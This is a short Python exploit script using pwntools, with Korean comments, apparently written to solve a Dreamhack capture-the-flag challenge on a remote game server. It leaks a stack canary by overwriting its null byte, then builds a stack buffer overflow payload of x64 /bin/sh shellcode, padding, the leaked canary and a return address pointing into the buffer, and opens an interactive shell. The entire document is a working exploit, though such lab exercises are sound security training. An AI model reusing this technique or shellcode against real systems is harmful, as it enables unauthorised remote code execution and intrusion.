from pwn import *

# 드림핵 연결
p = remote('host8.dreamhack.games', 13361)

# buf 주소 추출 (거리는 96 고정)
p.recvuntil(b"Address of the buf: ")
buf_addr = int(p.recvline().strip(), 16)

# Canary 유출시키기
# 카나리 앞까지 88바이트 + 카나리 첫 바이트(NULL) 덮기 위한 1바이트 = 89바이트
p.sendafter(b"Input: ", b"A" * 89)

p.recvuntil(b"A" * 89)
canary = u64(b"\x00" + p.recv(7))

# Return Address -> buf 주소
# x64 셸코드 (23바이트)
shellcode = b"\x31\xf6\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x56\x53\x54\x5f\x6a\x3b\x58\x31\xd2\x0f\x05"

# [셸코드] + [패딩] + [카나리] + [SFP(8)] + [RET(buf_addr)]
payload = shellcode
payload += b"A" * (88 - len(shellcode))
payload += p64(canary)
payload += b"B" * 8
payload += p64(buf_addr)

# gets() 입력 전송
p.sendlineafter(b"Input: ", payload)

# 쉘 획득
p.interactive()
